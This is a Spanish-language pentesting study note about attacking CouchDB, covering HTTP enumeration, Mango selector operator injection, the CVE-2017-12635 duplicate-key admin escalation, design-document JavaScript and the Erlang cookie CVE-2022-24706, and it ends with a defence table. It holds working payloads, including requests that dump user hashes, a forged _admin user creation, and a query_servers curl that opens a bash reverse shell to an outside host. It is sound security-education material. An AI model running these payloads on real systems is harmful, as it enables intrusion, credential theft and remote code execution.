---
tags:
  - Web/Red-Team
  - NoSQLi
  - Pentesting/Explotacion
Descripción: "Inyección de operadores en selectores Mango, la diferencia de parsers JSON que regala el rol _admin y la cadena de la cookie de Erlang hasta RCE"
Fecha de actualización: 2026-12-17
Nota previa: "[[10 - Elasticsearch y OpenSearch]]"
Nota siguiente: "[[12 - Firebase y Firestore]]"
Area: "[[NoSQL Injection.base|NoSQL Injection]]"
---

<mark style="background: #ADCCFFA6;">CouchDB es una base de datos documental cuya interfaz nativa **es** HTTP</mark>: cada base de datos es una ruta, cada documento una URL, y cada operación un verbo REST. Esa decisión de diseño la hace cómoda de atacar —un `curl` basta— y, sobre todo, la convierte en objetivo directo de cualquier [[02 - Identificación de SSRF|SSRF]] que alcance el puerto 5984.

Hereda del modelo documental la **inyección de operadores** vista en MongoDB, y añade dos clases propias: una diferencia entre parsers JSON y una vía de ejecución de código heredada de Erlang.

# La superficie HTTP

```shell-session
$ curl -s http://target:5984/                       # versión y nombre del nodo
{"couchdb":"Welcome","version":"3.3.3","git_sha":"...","features":["access-ready","partitioned",...]}
$ curl -s http://target:5984/_all_dbs               # todas las bases de datos
["_users","_replicator","app_prod","sessions"]
$ curl -s http://target:5984/app_prod/_all_docs?include_docs=true   # volcado completo
$ curl -s http://target:5984/_users/_all_docs?include_docs=true     # usuarios y hashes
$ curl -s http://target:5984/app_prod/_changes      # feed de cambios, incluidos los borrados
$ curl -s http://target:5984/_utils/                # Fauxton, la interfaz web de administración
```

<mark style="background: #FFB86CA6;">`_changes` merece una mención aparte</mark>: es un registro de todas las revisiones, así que puede devolver documentos que la aplicación considera borrados. Un "borrado" en CouchDB es una revisión nueva marcada con `_deleted: true`; el contenido anterior sigue ahí hasta que se compacta la base.

> [!info]+ La "admin party" y qué queda de ella
> Hasta CouchDB 2.x, una instalación recién arrancada no tenía administradores: **cualquiera que llegara al puerto era administrador**. Se la llamaba *admin party*. <mark style="background: #8000E1A6;">Desde CouchDB 3.0 el servidor **se niega a arrancar** sin un administrador configurado</mark>, y `bind_address` es `127.0.0.1` por defecto. Encontrar una CouchDB abierta y sin autenticación hoy implica versión 2.x o una configuración deliberada. La versión la da el `GET /` de arriba, gratis y sin credenciales.

# Inyección de operadores: los selectores Mango

Desde la versión 2.0, CouchDB ofrece **Mango**, un lenguaje de consulta declarativo deliberadamente parecido al de MongoDB, accesible por `POST /<db>/_find`:

```json
POST /app_prod/_find
{ "selector": { "email": "<entrada del usuario>" },
  "fields": ["_id", "email"], "limit": 25 }
```

Si el valor llega crudo, **toda la inyección de operadores de MongoDB aplica**, con los nombres que define Mango:

```json
{ "selector": { "email": { "$ne": null } } }
{ "selector": { "email": { "$gt": "" } } }
{ "selector": { "email": { "$regex": "^adm" } } }
{ "selector": { "email": { "$exists": true } } }
{ "selector": { "$or": [ { "role": "admin" }, { "email": { "$gt": "" } } ] } }
```

Dos diferencias operativas respecto a MongoDB que conviene tener presentes:

- <mark style="background: #FFB8EBA6;">**`fields` es la proyección**</mark>, y si la aplicación la deja controlar al cliente, pedir `["password_scheme","derived_key","salt"]` devuelve el material de la contraseña.
- **No hay `$where`**: Mango no evalúa JavaScript. El equivalente a la [[07 - Server-Side JavaScript Injection|SSJI]] en CouchDB son los *design documents*, que se tratan más abajo.

La [[05 - Extracción de datos ciega y automatización|extracción ciega]] con `$regex` anclado funciona exactamente igual que en MongoDB, incluido el truco de la búsqueda binaria con clases de carácter.

# CVE-2017-12635: dos parsers JSON, dos verdades

El fallo más instructivo de CouchDB, y un ejemplo de libro de **diferencia entre parsers** — la misma clase de bug que rompe la firma en [[13 - Ataque de envoltura de firma XML (XSW)|SAML]].

CouchDB procesaba el JSON de una petición con dos parsers distintos: el de **Erlang**, en la capa HTTP, y el de **JavaScript** (SpiderMonkey), en la función de validación de documentos. Los dos resuelven las **claves duplicadas** de forma distinta: uno se queda con la primera aparición y el otro con la última.

```http
PUT /_users/org.couchdb.user:attacker HTTP/1.1
Content-Type: application/json

{ "type": "user", "name": "attacker", "password": "attacker",
  "roles": [],                 ← esta la ve el validador: "no pide ser admin, adelante"
  "roles": ["_admin"] }        ← esta la guarda el motor: el usuario es administrador
```

<mark style="background: #FF5582A6;">El validador aprueba una petición y el motor persiste otra</mark>. El resultado es la creación de un usuario con rol `_admin` sin ninguna credencial previa. Encadenado con **CVE-2017-12636**, que permitía a un administrador cambiar la configuración `query_server` para que apuntara a un binario del sistema, la cadena completa iba de anónimo a RCE. Ambos se corrigieron en CouchDB 1.7.0 y 2.1.1 ([aviso oficial](https://docs.couchdb.org/en/stable/cve/2017-12635.html)).

> [!important]+ Por qué sigue mereciendo la pena saberlo
> El CVE está parcheado hace años, pero <mark style="background: #8000E1A6;">la clase de bug —dos componentes que interpretan el mismo input de forma distinta— es permanente</mark> y aparece una y otra vez: en el XSW de SAML, en el *request smuggling*, en las allow-lists de pipeline no recursivas. Cuando veas una arquitectura con un validador y un ejecutor que parsean por separado, la pregunta a hacerse siempre es "¿parsean igual?". Y la prueba, siempre la misma: duplicar una clave, cambiar el `Content-Type`, codificar de forma inusual.

# Design documents: el JavaScript de CouchDB

Las vistas de CouchDB se definen en *design documents*: documentos especiales (`_design/<nombre>`) con funciones JavaScript de `map`/`reduce` que el servidor ejecuta sobre cada documento.

```json
PUT /app_prod/_design/evil
{ "views": { "dump": { "map": "function(doc){ emit(doc._id, doc) }" } } }
```

<mark style="background: #FFB86CA6;">Si puedes escribir un design document, puedes ejecutar JavaScript del lado servidor y proyectar cualquier campo de cualquier documento</mark> — incluido el que la aplicación oculta. Requiere permiso de escritura sobre la base, así que no es el primer paso, pero es la escalada natural tras un bypass de autenticación.

La ejecución ocurre en un proceso externo (`couchjs`) con SpiderMonkey, con las mismas limitaciones que el [[07 - Server-Side JavaScript Injection|`$where` de MongoDB]]: sin red ni sistema de ficheros. La vía a RCE no es el sandbox, sino `query_server` — la configuración que decide **qué binario** ejecuta las vistas:

```shell-session
# Requiere ser administrador — es la segunda mitad de CVE-2017-12636
$ curl -X PUT 'http://admin:pass@target:5984/_node/_local/_config/query_servers/cmd' \
       -d '"/bin/bash -c \'bash -i >& /dev/tcp/10.10.14.5/443 0>&1\'"'
```

# CVE-2022-24706: la cookie de Erlang

CouchDB corre sobre la máquina virtual de Erlang, que expone un puerto de **distribución** para comunicarse entre nodos del cluster. La autenticación entre nodos es una "cookie" compartida — una cadena que, en instalaciones afectadas, tenía un valor por defecto conocido (`monster`).

<mark style="background: #FF5582A6;">Quien conoce la cookie y alcanza el puerto de distribución puede unirse al cluster como nodo y ejecutar código Erlang arbitrario</mark>, lo que es RCE como el usuario de CouchDB, sin pasar por la API HTTP ni por ninguna credencial de la base. Corregido en **CouchDB 3.2.2**, que deja de enlazar el puerto de distribución a todas las interfaces y exige una cookie generada.

El reconocimiento: `epmd` escucha en **4369** y revela los nodos registrados y su puerto de distribución.

```shell-session
$ nmap -p 4369,5984,9100-9200 --script epmd-info target
$ epmd -names -address target
```

Es el recordatorio de que <mark style="background: #8000E1A6;">una base de datos no es solo su puerto principal</mark>: CouchDB expone 4369 y el rango de distribución, Cassandra expone JMX, MongoDB expone el puerto HTTP de estado en despliegues antiguos.

# Defensa

| Medida | Qué cierra |
| - | - |
| **Nunca pasar entrada cruda a un `selector`** — construirlo en el servidor con allow-list de campos y operadores | Inyección Mango |
| Fijar `fields` en el servidor | Proyección de `derived_key`/`salt` |
| CouchDB ≥ 3.0 con administrador obligatorio y `bind_address` restringido | Acceso anónimo |
| Parchear ≥ 3.2.2 y cortafuegos sobre 4369 y el rango de distribución | CVE-2022-24706 |
| Denegar escritura de `_design/*` al usuario de la aplicación | Ejecución de vistas arbitrarias |
| Usuario por base de datos con permisos mínimos (`_security` por base) | Lectura y escritura cruzadas |

El último motor del recorrido invierte el modelo por completo: en Firebase, el cliente habla directamente con la base de datos y toda la autorización vive en unas reglas. [[12 - Firebase y Firestore]].

> [!info]+ Fuentes
> - [CouchDB — Mango `_find` y operadores del selector](https://docs.couchdb.org/en/stable/api/database/find.html) · [Design documents y vistas](https://docs.couchdb.org/en/stable/ddocs/views/intro.html)
> - [CouchDB — CVE-2017-12635](https://docs.couchdb.org/en/stable/cve/2017-12635.html) · [CVE-2017-12636](https://docs.couchdb.org/en/stable/cve/2017-12636.html) · [CVE-2022-24706](https://docs.couchdb.org/en/stable/cve/2022-24706.html)
> - [HackTricks — 5984 Pentesting CouchDB](https://book.hacktricks.wiki/en/network-services-pentesting/5984-pentesting-couchdb.html)
